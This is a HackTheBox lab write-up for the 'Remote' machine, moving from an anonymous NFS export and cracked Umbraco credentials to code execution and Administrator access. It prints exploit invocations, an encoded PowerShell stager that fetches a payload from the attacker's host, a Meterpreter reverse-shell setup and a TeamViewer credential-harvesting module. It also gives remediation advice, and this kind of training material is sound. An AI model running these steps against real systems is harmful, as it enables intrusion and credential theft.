# Remote — HackTheBox Writeup

**Platform:** HackTheBox | **Difficulty:** Easy | **Target IP:** 10.129.230.172 | **Attacker IP:** 10.10.15.130

## Machine info

![Machine card](images/01-machine-card.png)

## Summary

**Remote** is a HackTheBox machine built around an anonymously mountable NFS export that disclosed the source code and credential database of an Umbraco CMS installation, enabling authenticated remote code execution and a subsequent credential harvesting path to Administrator.

**Attack chain:** NFS Anonymous Export → Umbraco CMS Source and Credential Disclosure → SHA1 Hash Cracking → Umbraco Authenticated Remote Code Execution → Meterpreter via Web Delivery → TeamViewer Credential Harvesting → Administrator

## 1. Reconnaissance

Reconnaissance began with a TCP port scan.

```
nmap -sS -sV -sC -oN scan.txt 10.129.230.172

PORT     STATE SERVICE       VERSION
21/tcp   open  ftp           Microsoft ftpd
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
| ftp-syst: 
|_  SYST: Windows_NT
80/tcp   open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Home - Acme Widgets
111/tcp  open  rpcbind?
| rpcinfo: 
|   program version    port/proto  service
|   100003  2,3         2049/udp   nfs
|   100003  2,3         2049/udp6  nfs
|   100003  2,3,4       2049/tcp   nfs
|   100003  2,3,4       2049/tcp6  nfs
|   100005  1,2,3       2049/tcp   mountd
|   100005  1,2,3       2049/tcp6  mountd
|   100005  1,2,3       2049/udp   mountd
|_  100005  1,2,3       2049/udp6  mountd
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
2049/tcp open  mountd        1-3 (RPC #100005)
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: 59m59s
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2026-12-23T10:35:26
|_  start_date: N/A
```

The scan found an exposed NFS service alongside standard Windows and RPC services, prompting enumeration of the available NFS exports.

## 2. NFS Mount and Umbraco Disclosure

The exported share list was queried:

```
showmount -e 10.129.230.172

Export list for 10.129.230.172:
/site_backups (everyone)
```

The `/site_backups` export was mountable by `everyone`, with no host or credential restriction. It was mounted locally for inspection:

```
sudo mount -t nfs -o vers=3,nolock 10.129.230.172:/site_backups ~/HTB/site_backups/
```

The mounted directory contained the full source tree of an ASP.NET web application, including an `App_Data` folder and `Web.config`, which identified the application as Umbraco CMS and exposed the ASP.NET `machineKey` in plain text:

```
<add key="umbracoConfigurationStatus" value="7.12.4" />

<machineKey validationKey="2D56EBC66956E070A0B01081434DA66BEDF1C7241EC4BEEC7FAB3E6A0ABDE4F5" decryptionKey="5679E8E158BC850DE4A7172AA5F651D357EB4A5343A5DD03F9F9B022B5EEAB69" validation="HMACSHA256" decryption="AES" />
```

A string extraction against the embedded SQL CE database inside `App_Data` further exposed the stored user credentials:

```
strings App_Data/Umbraco.sdf

Administratoradmindefaulten-US
Administratoradmindefaulten-USb22924d5-57de-468e-9df4-0961cf6aa30d
Administratoradminb8be16afba8c314ad33d812f22a04991b90e2aaa{"hashAlgorithm":"SHA1"}en-USf8512f97-cab1-4a4b-a49f-0a2054c47a1d
adminadmin@htb.localb8be16afba8c314ad33d812f22a04991b90e2aaa{"hashAlgorithm":"SHA1"}admin@htb.localen-USfeb1a998-d3bf-406a-b30b-e269d7abdf50
adminadmin@htb.localb8be16afba8c314ad33d812f22a04991b90e2aaa{"hashAlgorithm":"SHA1"}admin@htb.localen-US82756c26-4321-4d27-b429-1b5c7c4f882f
```

The `admin` and `Administrator` accounts shared an identical, unsalted SHA1 hash, crackable via precomputed hash databases.

## 3. Authenticated Remote Code Execution via Umbraco

The recovered SHA1 hash was submitted to CrackStation, which returned the corresponding plaintext password:

![CrackStation result](images/02-crackstation.png)

A public exploit search for the identified Umbraco version returned a matching authenticated remote code execution script:

```
searchsploit Umbraco

---------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                    |  Path
---------------------------------------------------------------------------------- ---------------------------------
Umbraco 8.14.1 - 'baseUrl' Server-Side Request Forgery (SSRF)                      | aspx/webapps/50462.txt
Umbraco CMS - Remote Command Execution (Metasploit)                               | windows/webapps/19671.rb
Umbraco CMS 7.12.4 - Authenticated Remote Code Execution (RCE) (1)                | aspx/webapps/46153.py
Umbraco CMS 7.12.4 - Authenticated Remote Code Execution (RCE) (2)                | aspx/webapps/49488.py
Umbraco CMS 8.9.1 - Directory Traversal                                           | aspx/webapps/50241.py
Umbraco CMS SeoChecker Plugin 1.9.2 - Cross-Site Scripting (XSS)                  | php/webapps/44988.txt
---------------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
```

The matching script was retrieved locally:

```
searchsploit -m aspx/webapps/49488.py
```

It was executed against the target with the recovered credentials, confirming code execution with a native command:

```
python3 49488.py -u admin@htb.local -p baconandcheese -i 'http://10.129.230.172' -c whoami

iis apppool\defaultapppool
```

Further enumeration confirmed the target environment:

```
python3 49488.py -u admin@htb.local -p baconandcheese -i 'http://10.129.230.172' -c systeminfo

Host Name:                 REMOTE
OS Name:                   Microsoft Windows Server 2019 Standard
OS Version:                10.0.17763 N/A Build 17763
OS Manufacturer:           Microsoft Corporation
OS Configuration:          Standalone Server
OS Build Type:             Multiprocessor Free
Registered Owner:          Windows User
Registered Organization:   
Product ID:                00429-00521-62775-AA801
Original Install Date:     2/19/2020, 3:03:29 PM
System Boot Time:          12/22/2026, 9:20:28 PM
System Manufacturer:       VMware, Inc.
System Model:              VMware7,1
System Type:               x64-based PC
Processor(s):              2 Processor(s) Installed.
                           [01]: AMD64 Family 25 Model 1 Stepping 1 AuthenticAMD ~2445 Mhz
                           [02]: AMD64 Family 25 Model 1 Stepping 1 AuthenticAMD ~2445 Mhz
BIOS Version:              VMware, Inc. VMW71.00V.24504846.B64.2501180334, 1/18/2025
Windows Directory:         C:\Windows
System Directory:          C:\Windows\system32
Boot Device:               \Device\HarddiskVolume2
System Locale:             en-us;English (United States)
Input Locale:              en-us;English (United States)
Time Zone:                 (UTC-05:00) Eastern Time (US & Canada)
Total Physical Memory:     2,047 MB
Available Physical Memory: 750 MB
Virtual Memory: Max Size:  2,431 MB
Virtual Memory: Available: 1,168 MB
Virtual Memory: In Use:    1,263 MB
Page File Location(s):     C:\pagefile.sys
Domain:                    WORKGROUP
Logon Server:              N/A
Hotfix(s):                 4 Hotfix(s) Installed.
                           [01]: KB4534119
                           [02]: KB4516115
                           [03]: KB4523204
                           [04]: KB4464455
Network Card(s):           1 NIC(s) Installed.
                           [01]: vmxnet3 Ethernet Adapter
                                 Connection Name: Ethernet0 2
                                 DHCP Enabled:    Yes
                                 DHCP Server:     10.10.10.2
                                 IP address(es)
                                 [01]: 10.129.230.172
                                 [02]: fe80::a484:4b2d:ec1:58ec
                                 [03]: dead:beef::a484:4b2d:ec1:58ec
Hyper-V Requirements:      A hypervisor has been detected. Features required for Hyper-V will not be displayed.
```

## 4. Interactive Shell via Metasploit Web Delivery

Since the `49488.py` script could only execute standalone binaries, Metasploit's `web_delivery` module was configured to generate a PowerShell Meterpreter stager:

```
msf > use exploit/multi/script/web_delivery
msf exploit(multi/script/web_delivery) > set target PSH
msf exploit(multi/script/web_delivery) > set payload windows/x64/meterpreter/reverse_tcp
msf exploit(multi/script/web_delivery) > set srvhost 10.10.15.130
msf exploit(multi/script/web_delivery) > set lhost 10.10.15.130
msf exploit(multi/script/web_delivery) > exploit

[*] Started reverse TCP handler on 10.10.15.130:4444 
[*] Using URL: http://10.10.15.130:8080/jU4FMK0
[*] Server started.
[*] Run the following command on the target machine:
powershell.exe -nop -w hidden -e WwBOAGUAdAAuAFMAZQByAHYAaQBjAGUAUABvAGkAbgB0AE0AYQBuAGEAZwBlAHIAXQA6ADoAUwBlAGMAdQByAGkAdAB5AFAAcgBvAHQAbwBjAG8AbAA9AFsATgBlAHQALgBTAGUAYwB1AHIAaQB0AHkAUAByAG8AdABvAGMAbwBsAFQAeQBwAGUAXQA6ADoAVABsAHMAMQAyADsAJABmAEgAbQA9AG4AZQB3AC0AbwBiAGoAZQBjAHQAIABuAGUAdAAuAHcAZQBiAGMAbABpAGUAbgB0ADsAaQBmACgAWwBTAHkAcwB0AGUAbQAuAE4AZQB0AC4AVwBlAGIAUAByAG8AeAB5AF0AOgA6AEcAZQB0AEQAZQBmAGEAdQBsAHQAUAByAG8AeAB5ACgAKQAuAGEAZABkAHIAZQBzAHMAIAAtAG4AZQAgACQAbgB1AGwAbAApAHsAJABmAEgAbQAuAHAAcgBvAHgAeQA9AFsATgBlAHQALgBXAGUAYgBSAGUAcQB1AGUAcwB0AF0AOgA6AEcAZQB0AFMAeQBzAHQAZQBtAFcAZQBiAFAAcgBvAHgAeQAoACkAOwAkAGYASABtAC4AUAByAG8AeAB5AC4AQwByAGUAZABlAG4AdABpAGEAbABzAD0AWwBOAGUAdAAuAEMAcgBlAGQAZQBuAHQAaQBhAGwAQwBhAGMAaABlAF0AOgA6AEQAZQBmAGEAdQBsAHQAQwByAGUAZABlAG4AdABpAGEAbABzADsAfQA7AEkARQBYACAAKAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQAwAC4AMQAwAC4AMQA1AC4AMQAzADAAOgA4ADAAOAAwAC8AagBVADQARgBNAEsAMAAvAE8AQQBLAGcARgBFAHAAcQBkAEYAUAB1ACcAKQApADsASQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAEQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADAALgAxADAALgAxADUALgAxADMAMAA6ADgAMAA4ADAALwBqAFUANABGAE0ASwAwACcAKQApADsA
```

The generated command was executed on the target through the same `49488.py` script:

```
python3 49488.py -u admin@htb.local -p baconandcheese -i 'http://10.129.230.172' -c powershell.exe -a '-nop -w hidden -e WwBOAGUAdAAuAFMAZQByAHYAaQBjAGUAUABvAGkAbgB0AE0AYQBuAGEAZwBlAHIAXQA6ADoAUwBlAGMAdQByAGkAdAB5AFAAcgBvAHQAbwBjAG8AbAA9AFsATgBlAHQALgBTAGUAYwB1AHIAaQB0AHkAUAByAG8AdABvAGMAbwBsAFQAeQBwAGUAXQA6ADoAVABsAHMAMQAyADsAJABmAEgAbQA9AG4AZQB3AC0AbwBiAGoAZQBjAHQAIABuAGUAdAAuAHcAZQBiAGMAbABpAGUAbgB0ADsAaQBmACgAWwBTAHkAcwB0AGUAbQAuAE4AZQB0AC4AVwBlAGIAUAByAG8AeAB5AF0AOgA6AEcAZQB0AEQAZQBmAGEAdQBsAHQAUAByAG8AeAB5ACgAKQAuAGEAZABkAHIAZQBzAHMAIAAtAG4AZQAgACQAbgB1AGwAbAApAHsAJABmAEgAbQAuAHAAcgBvAHgAeQA9AFsATgBlAHQALgBXAGUAYgBSAGUAcQB1AGUAcwB0AF0AOgA6AEcAZQB0AFMAeQBzAHQAZQBtAFcAZQBiAFAAcgBvAHgAeQAoACkAOwAkAGYASABtAC4AUAByAG8AeAB5AC4AQwByAGUAZABlAG4AdABpAGEAbABzAD0AWwBOAGUAdAAuAEMAcgBlAGQAZQBuAHQAaQBhAGwAQwBhAGMAaABlAF0AOgA6AEQAZQBmAGEAdQBsAHQAQwByAGUAZABlAG4AdABpAGEAbABzADsAfQA7AEkARQBYACAAKAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQAwAC4AMQAwAC4AMQA1AC4AMQAzADAAOgA4ADAAOAAwAC8AagBVADQARgBNAEsAMAAvAE8AQQBLAGcARgBFAHAAcQBkAEYAUAB1ACcAKQApADsASQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAEQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADAALgAxADAALgAxADUALgAxADMAMAA6ADgAMAA4ADAALwBqAFUANABGAE0ASwAwACcAKQApADsA'
```

This returned a Meterpreter session:

```
[*] 10.129.230.172   web_delivery - Delivering AMSI Bypass (1379 bytes)
[*] 10.129.230.172   web_delivery - Delivering Payload (3733 bytes)
[*] Sending stage (262332 bytes) to 10.129.230.172
[*] Meterpreter session 1 opened (10.10.15.130:4444 -> 10.129.230.172:49715) at 2026-12-23 06:51:24 -0500
```

The active session was listed:

```
msf exploit(multi/script/web_delivery) > sessions

Active sessions
===============

  Id  Name  Type                     Information                          Connection
  --  ----  ----                     -----------                          ----------
  1         meterpreter x64/windows  IIS APPPOOL\DefaultAppPool @ REMOTE  10.10.15.130:4444 -> 10.129.230.172:49715 (10.129.230.172)
```

It was interacted with:

```
msf exploit(multi/script/web_delivery) > sessions 1
[*] Starting interaction with 1...

meterpreter > 
```

A native shell was spawned from the Meterpreter session:

```
meterpreter > shell
Process 4100 created.
Channel 32 created.
Microsoft Windows [Version 10.0.17763.107]
(c) 2018 Microsoft Corporation. All rights reserved.

c:\windows\system32\inetsrv>
```

The Public Desktop directory was listed:

```
c:\Users\Public\Desktop>dir
 Volume in drive C has no label.
 Volume Serial Number is D582-9880

 Directory of c:\Users\Public\Desktop

01/09/2024  09:48 AM    <DIR>          .
01/09/2024  09:48 AM    <DIR>          ..
02/20/2020  02:14 AM             1,191 TeamViewer 7.lnk
12/22/2026  09:21 PM                34 user.txt
               2 File(s)          1,225 bytes
               2 Dir(s)  13,321,011,200 bytes free
```

The listing revealed the user's target file, which was read from the desktop:

![User target file](images/03-user-flag.png)

## 5. Privilege Escalation via TeamViewer Credential Harvesting

The directory listing also revealed a `TeamViewer 7.lnk` shortcut, suggesting a stored credential worth harvesting. With the session backgrounded, `post/windows/gather/credentials/teamviewer_passwords` was run against it:

```
msf exploit(multi/script/web_delivery) > use post/windows/gather/credentials/teamviewer_passwords
msf post(windows/gather/credentials/teamviewer_passwords) > set session 1
```

Running the module against the session recovered the stored TeamViewer credential:

![TeamViewer credentials recovered](images/04-teamviewer-password.png)

The recovered credentials authenticated as `Administrator` via Evil-WinRM:

![Evil-WinRM session opened via recovered TeamViewer credentials](images/05-evilwinrm-login.png)

The target file was present directly on `Administrator`'s desktop:

![Root target file](images/06-root-flag.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| `/site_backups` NFS export was mountable anonymously by `everyone`, exposing full application source and credentials | Restrict NFS exports to specific trusted hosts and require authentication |
| ASP.NET `machineKey` and user credentials were stored in plain text inside a world-readable export | Remove configuration secrets and databases from any network-exported path |
| `admin` password was hashed with unsalted SHA1 | Use a modern salted hashing scheme with sufficient work factor |
| Umbraco 7.12.4 back office allowed authenticated remote code execution | Upgrade to a patched Umbraco version and restrict back office access |
| TeamViewer stored an unattended access password readable by a local process | Disable unattended access or store credentials in a protected credential vault |
